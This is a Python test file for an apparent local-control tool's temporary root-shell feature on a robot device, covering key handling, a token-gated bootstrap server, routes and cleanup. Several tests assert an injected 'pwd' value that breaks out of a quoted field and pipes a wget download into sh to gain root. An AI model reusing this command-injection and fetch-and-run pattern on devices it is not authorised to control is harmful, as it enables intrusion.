"""Temporary root shell (root_shell.py): session-only SSH under /tmp, ingress routes, key handling,
device-only bootstrap assets and the isolated 4/6 action. guard.py stays byte-identical."""
import asyncio
import base64
import hashlib
import json
import logging
import os
import shutil
import stat
import struct
import subprocess
from pathlib import Path
from types import SimpleNamespace

import pytest

from mova_local import root_shell
from mova_local.broker import RobotOffline
from mova_local.config import Config
from mova_local.guard import Guard
from mova_local.robot import Robot
from mova_local.store import Store
from mova_local.uploads import Uploads

DID = "1000000001"
GUARD_SHA256 = "4269bd9eaccd230437c0234f8485dcfb5e6079521c43f46caacd4a7b0aaa4454"
PRIVATE = b"-----BEGIN EC PRIVATE KEY-----\nplaceholder-private-key\n-----END EC PRIVATE KEY-----\n"
SID = "a" * 24
TOKEN = "b" * 32


def pub_line(sid=SID):
    return f"ecdsa-sha2-nistp256 {base64.b64encode(b'x' * 70).decode()} mova-local-root-shell-{sid}"


def uploaded_ed25519(comment="user@example.test"):
    def ssh_string(raw):
        return struct.pack(">I", len(raw)) + raw
    blob = ssh_string(b"ssh-ed25519") + ssh_string(bytes(range(32)))
    line = f"ssh-ed25519 {base64.b64encode(blob).decode()}"
    return f"{line} {comment}" if comment else line


def cfg(**kw):
    base = dict(root_shell=True, root_shell_host="", device_ip="192.0.2.7", advertise_host="192.0.2.10",
                upload_http_port=19980)
    return SimpleNamespace(**{**base, **kw})


class FakeRobot:
    def __init__(self):
        self.actions = []
        self.offline = False

    def root_shell_action(self, name, object_name, pwd):
        if self.offline:
            raise RobotOffline("robot offline")
        self.actions.append((name, object_name, pwd))


class Req:
    def __init__(self, method="GET", path=""):
        self.method, self.path = method, path


def wired(monkeypatch):
    monkeypatch.setattr(root_shell.shutil, "which", lambda name: "/usr/bin/openssl" if name == "openssl" else None)


def read_system(rs, monkeypatch, start_up=True, stop_down=True):
    """Fake the network probes and key generation; returns what the route sent to the robot and the waits seen."""
    waits = []

    async def fake_ssh_up(host, port=root_shell.SSH_PORT, timeout=root_shell.PROBE_TIMEOUT):
        return False

    async def fake_wait(host, present, timeout, port=root_shell.SSH_PORT):
        waits.append((host, present, timeout))
        return start_up if present else stop_down

    seen = []

    def fake_keygen(sid):
        seen.append(sid)
        return PRIVATE, pub_line(sid)

    monkeypatch.setattr(root_shell, "ssh_up", fake_ssh_up)
    monkeypatch.setattr(root_shell, "wait_ssh", fake_wait)
    rs = root_shell.RootShell(Store(rs), cfg(), FakeRobot(), keygen=fake_keygen)
    return rs, waits, seen


async def route(rs, method, path, body=None):
    return await rs.routes[(method, "/api/setup/root-shell/" + path)][0](None, None, body)


def test_guard_source_hash_is_unchanged():
    p = Path(root_shell.__file__).with_name("guard.py")
    assert hashlib.sha256(p.read_bytes()).hexdigest() == GUARD_SHA256


def test_key_generation_makes_a_matching_ec_public_line(tmp_path):
    if shutil.which("openssl") is None:
        pytest.skip("openssl CLI not installed")
    key, line = root_shell.new_session_key(SID)
    assert key.startswith(b"-----BEGIN EC PRIVATE KEY-----") and b"-----END EC PRIVATE KEY-----" in key
    assert root_shell._pub_line_ok(line, SID)
    assert SID in line and key.decode() not in line
    if shutil.which("ssh-keygen"):
        path = tmp_path / "key"
        path.write_bytes(key)
        os.chmod(path, 0o600)
        done = subprocess.run(["ssh-keygen", "-y", "-f", str(path)], capture_output=True, text=True, check=True)
        assert done.stdout.strip().split()[:2] == line.split()[:2]


def test_scripts_only_use_tmp_and_the_existing_rsa_host_key():
    state = {"session": SID, "token": TOKEN, "public_key": pub_line(), "host": "192.0.2.7",
             "created": 1000.0, "port": root_shell.SSH_PORT}
    start = root_shell._start_script(state, "192.0.2.10", 19980).decode()
    stop = root_shell._stop_script(state).decode()
    assert "D=/tmp/.mova-rs" in start and "/tmp/.ssh/authorized_keys" in start and "/tmp/.ssh/ak.new" in start
    assert "chmod 700 \"$D\" /tmp/.ssh" in start and "chmod 600 /tmp/.ssh/ak.new" in start
    assert "wget -qO \"$D/d.new\"" in start and "curl -fsS -o \"$D/d.new\"" in start
    assert root_shell.DROPBEAR_SHA256 in start and "sha256sum" in start
    assert state["public_key"] in start and root_shell.KEY_MARKER in start
    assert "K=/etc/dropbear/dropbear_rsa_host_key" in start and "dss" not in start
    assert "-s -g -j -k -m -E -T 3 -p 22" in start and "-r \"$K\"" in start
    assert "/data" not in start
    assert "grep -v" in stop and root_shell.KEY_MARKER + SID in stop
    assert "rmdir /tmp/.ssh" in stop and "rm -rf \"$D\"" in stop and "/data" not in stop


def test_serve_only_to_device_with_matching_token(tmp_path, monkeypatch):
    rs, _, _ = read_system(tmp_path, monkeypatch)
    rs._write_state({"session": SID, "token": TOKEN, "public_key": pub_line(), "host": "192.0.2.7",
                     "created": 1000.0, "port": root_shell.SSH_PORT})
    good = f"/root-shell/{TOKEN}/b"
    status, body, headers = rs.serve(Req("GET", good), True)
    assert status == 200 and body == rs._binary() and headers["Content-Length"] == str(len(body))
    assert headers["Cache-Control"] == "no-store" and headers["X-Content-Type-Options"] == "nosniff"
    assert rs.serve(Req("GET", good), False)[0] == 403
    assert rs.serve(Req("GET", f"/root-shell/{'c' * 32}/b"), True)[0] == 404
    assert rs.serve(Req("GET", f"/root-shell/{TOKEN}/z"), True)[0] == 404
    assert rs.serve(Req("GET", f"/root-shell/{TOKEN}/../s"), True)[0] == 404
    assert rs.serve(Req("POST", good), True) is None
    status, body, headers = rs.serve(Req("HEAD", f"/root-shell/{TOKEN}/s"), True)
    assert status == 200 and headers["Content-Type"].startswith("text/x-shellscript")
    assert b"U='http://192.0.2.10:19980/root-shell/" + TOKEN.encode() + b"'" in body
    assert b'"$U/b"' in body
    assert b"mova-local-root-shell-" + SID.encode() in body
    assert rs.serve(Req("HEAD", f"/root-shell/{TOKEN}/x"), True)[1].startswith(b"#!/bin/sh")
    (tmp_path / root_shell.STATE_FILE).write_text("not json")
    assert rs.serve(Req("GET", good), True)[0] == 404


def test_start_generated_key_status_and_stop(tmp_path, monkeypatch, caplog):
    wired(monkeypatch)
    caplog.set_level(logging.DEBUG)
    rs, waits, seen = read_system(tmp_path, monkeypatch)
    assert ("POST", "/api/setup/root-shell/key") not in rs.routes
    # status before and option/confirmation refusals
    st = asyncio.run(route(rs, "GET", "status"))[1]
    assert st["ok"] and st["wired"] and st["option"] and not st["active"]
    assert "download_pending" not in st
    status, body, _ = asyncio.run(route(rs, "POST", "start", {"confirm": "ROOT SHELL"}))
    assert status == 400 and body["ok"] is False
    status, body, _ = asyncio.run(route(rs, "POST", "start", {"confirm": "ROOT SHELL", "temporary_root_ssh": True,
                                                              "extra": 1}))
    assert status == 400
    assert rs.robot.actions == [] and not (tmp_path / root_shell.STATE_FILE).exists()
    # configured option off: 403
    off = root_shell.RootShell(Store(tmp_path), cfg(root_shell=False), FakeRobot())
    assert asyncio.run(route(off, "POST", "start", {"confirm": "ROOT SHELL", "temporary_root_ssh": True}))[0] == 403
    # valid start: the generated private key is returned live in the start answer
    status, body, _ = asyncio.run(route(rs, "POST", "start", {"confirm": "ROOT SHELL", "temporary_root_ssh": True}))
    assert status == 200 and body["ok"] and body["active"] and body["host"] == "192.0.2.7"
    assert (body["port"], body["user"], body["key_name"], body["key_source"]) == \
        (22, "root", root_shell.KEY_NAME, "generated")
    assert body["private_key"] == PRIVATE.decode()
    assert body["ssh_command"] == "ssh -i mova-root-shell-key -p 22 root@192.0.2.7"
    assert "download_token" not in body and "key_ttl_s" not in body
    state = json.loads((tmp_path / root_shell.STATE_FILE).read_text())
    assert state["session"] == seen[0] and state["host"] == "192.0.2.7"
    assert state["public_key"] == pub_line(seen[0]) and PRIVATE.decode() not in json.dumps(state)
    path = tmp_path / root_shell.STATE_FILE
    assert stat.S_IMODE(path.stat().st_mode) == 0o600
    assert stat.S_IMODE(path.parent.stat().st_mode) == 0o700
    assert waits == [("192.0.2.7", True, root_shell.START_WAIT)]
    name, obj, pwd = rs.robot.actions[0]
    assert name == root_shell.ACTION_NAME and obj == f"mova_root_shell_{seen[0]}_s.jpg"
    assert pwd == (f"A';wget -qO- http://192.0.2.10:19980/root-shell/{state['token']}/s|sh;exit 0;"
                   f"PASSWD='{root_shell.INJECT_TAIL}")
    assert len(pwd) <= root_shell.INJECT_MAX and '"' not in pwd and "\n" not in pwd
    # status active, never key material
    st = asyncio.run(route(rs, "GET", "status"))[1]
    assert st["active"] and PRIVATE.decode() not in json.dumps(st)
    assert state["public_key"] not in json.dumps(st)
    # second start refused
    assert asyncio.run(route(rs, "POST", "start", {"confirm": "ROOT SHELL", "temporary_root_ssh": True}))[0] == 409
    # stop: cleanup action, wait for SSH to disappear, state removed
    assert asyncio.run(route(rs, "POST", "stop", {"x": 1}))[0] == 400
    start_token = state["token"]
    status, body2, _ = asyncio.run(route(rs, "POST", "stop", {}))
    assert status == 200 and body2 == {"ok": True, "active": False}
    assert waits[-1] == ("192.0.2.7", False, root_shell.STOP_WAIT)
    name, obj, pwd = rs.robot.actions[1]
    assert obj == f"mova_root_shell_{seen[0]}_x.jpg"
    assert f"/root-shell/{start_token}/x" in pwd
    assert not path.exists()
    assert asyncio.run(route(rs, "GET", "status"))[1]["active"] is False
    # stopping again is a no-op
    assert asyncio.run(route(rs, "POST", "stop", {}))[1] == {"ok": True, "active": False}
    logged = "\n".join(r.getMessage() for r in caplog.records)
    assert PRIVATE.decode() not in logged and state["public_key"] not in logged
    assert pwd not in logged and start_token not in logged


def test_start_with_uploaded_public_key(tmp_path, monkeypatch):
    wired(monkeypatch)
    rs, waits, seen = read_system(tmp_path, monkeypatch)
    uploaded = uploaded_ed25519()
    status, body, _ = asyncio.run(route(rs, "POST", "start", {
        "confirm": "ROOT SHELL", "temporary_root_ssh": True, "public_key": uploaded}))
    assert status == 200 and body["ok"] and body["active"]
    assert body["key_source"] == "uploaded" and "private_key" not in body and "key_name" not in body
    assert body["ssh_command"] == "ssh -p 22 root@192.0.2.7"
    assert seen == []  # no key generation needed
    state = json.loads((tmp_path / root_shell.STATE_FILE).read_text())
    line = uploaded.rsplit(" ", 1)[0]  # uploaded comment is replaced by our cleanup marker
    assert state["public_key"] == f"{line} {root_shell.KEY_MARKER}{state['session']}"
    assert root_shell._pub_line_ok(state["public_key"], state["session"])
    # the uploaded line is what the bootstrap script writes; stop removes the marker
    status, reply, _ = asyncio.run(route(rs, "POST", "stop", {}))
    assert status == 200 and reply == {"ok": True, "active": False}
    assert waits == [("192.0.2.7", True, root_shell.START_WAIT), ("192.0.2.7", False, root_shell.STOP_WAIT)]
    assert not (tmp_path / root_shell.STATE_FILE).exists()


@pytest.mark.parametrize("bad", [
    "",
    "not a key",
    "ssh-dss " + base64.b64encode(b"x" * 60).decode(),
    uploaded_ed25519().rsplit(" ", 1)[0] + "\n" + uploaded_ed25519(),
    "no-port-forwarding " + uploaded_ed25519(),
    "ssh-rsa " + uploaded_ed25519().split()[1],
    "ssh-ed25519 " + base64.b64encode(b"short").decode(),
    "ssh-ed25519 " + "A" * 5000,
    7,
    None,
])
def test_invalid_uploaded_public_key_is_refused(tmp_path, monkeypatch, bad):
    wired(monkeypatch)
    rs, _, seen = read_system(tmp_path, monkeypatch)
    status, body, _ = asyncio.run(route(rs, "POST", "start", {
        "confirm": "ROOT SHELL", "temporary_root_ssh": True, "public_key": bad}))
    assert status == 400 and body["ok"] is False and "public_key" in body["error"]
    assert rs.robot.actions == [] and seen == []
    assert not (tmp_path / root_shell.STATE_FILE).exists()


def test_stop_keeps_state_when_cleanup_wait_fails(tmp_path, monkeypatch):
    wired(monkeypatch)
    rs, waits, seen = read_system(tmp_path, monkeypatch, stop_down=False)
    status, body, _ = asyncio.run(route(rs, "POST", "start", {"confirm": "ROOT SHELL", "temporary_root_ssh": True}))
    assert status == 200
    status, body, _ = asyncio.run(route(rs, "POST", "stop", {}))
    assert status == 502 and body["ok"] is False and "still answers" in body["error"]
    assert (tmp_path / root_shell.STATE_FILE).exists()


def test_failed_start_sends_cleanup_and_removes_state(tmp_path, monkeypatch):
    wired(monkeypatch)
    rs, waits, seen = read_system(tmp_path, monkeypatch, start_up=False)
    status, body, _ = asyncio.run(route(rs, "POST", "start", {"confirm": "ROOT SHELL", "temporary_root_ssh": True}))
    assert status == 502 and body["ok"] is False and "nothing is left" in body["error"]
    assert [a[1] for a in rs.robot.actions] == [f"mova_root_shell_{seen[0]}_s.jpg",
                                                f"mova_root_shell_{seen[0]}_x.jpg"]
    assert not (tmp_path / root_shell.STATE_FILE).exists()
    st = asyncio.run(route(rs, "GET", "status"))[1]
    assert not st["active"]


def test_existing_ssh_listener_is_refused(tmp_path, monkeypatch):
    wired(monkeypatch)
    rs, _, _ = read_system(tmp_path, monkeypatch)

    async def up(host, port=root_shell.SSH_PORT, timeout=root_shell.PROBE_TIMEOUT):
        return True

    monkeypatch.setattr(root_shell, "ssh_up", up)
    status, body, _ = asyncio.run(route(rs, "POST", "start", {"confirm": "ROOT SHELL", "temporary_root_ssh": True}))
    assert status == 409 and "already listening" in body["error"]
    assert rs.robot.actions == [] and not (tmp_path / root_shell.STATE_FILE).exists()


def test_root_shell_host_overrides_the_connection_peer(tmp_path, monkeypatch):
    wired(monkeypatch)
    # a NAT/forwarder: connections arrive from 192.0.2.7, the robot itself answers SSH at 198.51.100.9
    base = cfg(root_shell_host="198.51.100.9")
    waits = []

    async def fake_ssh_up(host, port=root_shell.SSH_PORT, timeout=root_shell.PROBE_TIMEOUT):
        return False

    async def fake_wait(host, present, timeout, port=root_shell.SSH_PORT):
        waits.append((host, present, timeout))
        return True

    monkeypatch.setattr(root_shell, "ssh_up", fake_ssh_up)
    monkeypatch.setattr(root_shell, "wait_ssh", fake_wait)
    rs = root_shell.RootShell(Store(tmp_path), base, FakeRobot(),
                              keygen=lambda sid: (PRIVATE, pub_line(sid)))
    st = asyncio.run(route(rs, "GET", "status"))[1]
    assert st["host"] == "198.51.100.9"
    status, body, _ = asyncio.run(route(rs, "POST", "start", {"confirm": "ROOT SHELL", "temporary_root_ssh": True}))
    assert status == 200 and body["host"] == "198.51.100.9" and body["ssh_command"].endswith("root@198.51.100.9")
    # the bootstrap URL still uses advertise_host, not the SSH host
    pwd = rs.robot.actions[0][2]
    assert "http://192.0.2.10:19980/root-shell/" in pwd and "198.51.100.9" not in pwd
    assert waits == [("198.51.100.9", True, root_shell.START_WAIT)]
    # device_ip must still be a valid peer so uploads.py can gate the bootstrap requests
    bad = root_shell.RootShell(Store(tmp_path / "b"), cfg(device_ip=""), FakeRobot())
    assert asyncio.run(route(bad, "POST", "start",
                             {"confirm": "ROOT SHELL", "temporary_root_ssh": True}))[0] == 409


def test_offline_robot_start_and_stop(tmp_path, monkeypatch):
    wired(monkeypatch)
    rs, _, _ = read_system(tmp_path, monkeypatch)
    rs.robot.offline = True
    with pytest.raises(RobotOffline):
        asyncio.run(route(rs, "POST", "start", {"confirm": "ROOT SHELL", "temporary_root_ssh": True}))
    assert not (tmp_path / root_shell.STATE_FILE).exists()
    # stop leaves the state in place when the robot cannot be reached, so the user can retry
    rs._write_state({"session": SID, "token": TOKEN, "public_key": pub_line(), "host": "192.0.2.7",
                     "created": 1000.0, "port": root_shell.SSH_PORT})
    with pytest.raises(RobotOffline):
        asyncio.run(route(rs, "POST", "stop", {}))
    assert (tmp_path / root_shell.STATE_FILE).exists()


def test_unreadable_state_answers_409(tmp_path, monkeypatch):
    wired(monkeypatch)
    rs, _, _ = read_system(tmp_path, monkeypatch)
    (tmp_path / root_shell.STATE_FILE).parent.mkdir(parents=True)
    (tmp_path / root_shell.STATE_FILE).write_text('{"session": "bad"}')
    assert asyncio.run(route(rs, "GET", "status"))[0] == 409
    assert asyncio.run(route(rs, "POST", "start", {"confirm": "ROOT SHELL", "temporary_root_ssh": True}))[0] == 409
    assert asyncio.run(route(rs, "POST", "stop", {}))[0] == 409


def test_uploads_serves_bootstrap_only_from_device(tmp_path, monkeypatch):
    wired(monkeypatch)
    rs, _, _ = read_system(tmp_path, monkeypatch)
    rs._write_state({"session": SID, "token": TOKEN, "public_key": pub_line(), "host": "192.0.2.7",
                     "created": 1000.0, "port": root_shell.SSH_PORT})
    u = Uploads(Store(tmp_path), "192.0.2.7", root_shell=rs)
    path = f"/root-shell/{TOKEN}/b"
    status, body, _ = asyncio.run(u.handle(SimpleNamespace(method="GET", path=path, peer="192.0.2.7")))
    assert status == 200 and body == rs._binary()
    assert asyncio.run(u.handle(SimpleNamespace(method="GET", path=path, peer="192.0.2.8")))[0] == 403
    assert asyncio.run(u.handle(SimpleNamespace(method="GET", path=f"/root-shell/{'c' * 32}/b",
                                                 peer="192.0.2.7")))[0] == 404
    # without a RootShell the path no longer falls through to the catch-all 200 "ok"
    plain = Uploads(Store(tmp_path), "192.0.2.7")
    assert asyncio.run(plain.handle(SimpleNamespace(method="GET", path=path, peer="192.0.2.7")))[0] == 404


class FakeBroker:
    def __init__(self, did=DID):
        self.did, self.sent, self.reachable = did, [], True

    def robot_reachable(self, topic):
        return self.reachable

    def send_to_robot(self, topic, payload):
        self.sent.append((topic, payload))

    def on_robot_publish(self, cb):
        pass

    def on_robot_state(self, cb):
        pass


def test_robot_root_shell_action_envelope_and_guard_untouched(tmp_path):
    broker = FakeBroker()
    robot = Robot(broker, Guard(Store(tmp_path)), Config(advertise_host="192.0.2.10",
                                                        tls_cert_file="unused", tls_key_file="unused"),
                  clock=lambda: 1_800_000_000.5)
    pwd = "A';echo placeholder"
    rid = robot.root_shell_action(root_shell.ACTION_NAME, f"mova_root_shell_{SID}_s.jpg", pwd)
    assert len(broker.sent) == 1 and broker.sent[0][0] == f"/ctrl/{DID}/"
    msg = json.loads(broker.sent[0][1])
    assert msg["id"] == rid and msg["method"] == "action" and msg["from"] == "userIot"
    assert msg["params"] == {"did": DID, "siid": 4, "aiid": 6, "in": [
        {"piid": 10, "value": json.dumps({"name": root_shell.ACTION_NAME,
                                          "object": f"mova_root_shell_{SID}_s.jpg", "pwd": pwd},
                                         separators=(",", ":"))}]}
    assert not (tmp_path / "ai_image_requests.txt").exists()  # the R3 ledger is not touched by this path
    broker.reachable = False
    with pytest.raises(RobotOffline):
        robot.root_shell_action(root_shell.ACTION_NAME, f"mova_root_shell_{SID}_s.jpg", pwd)
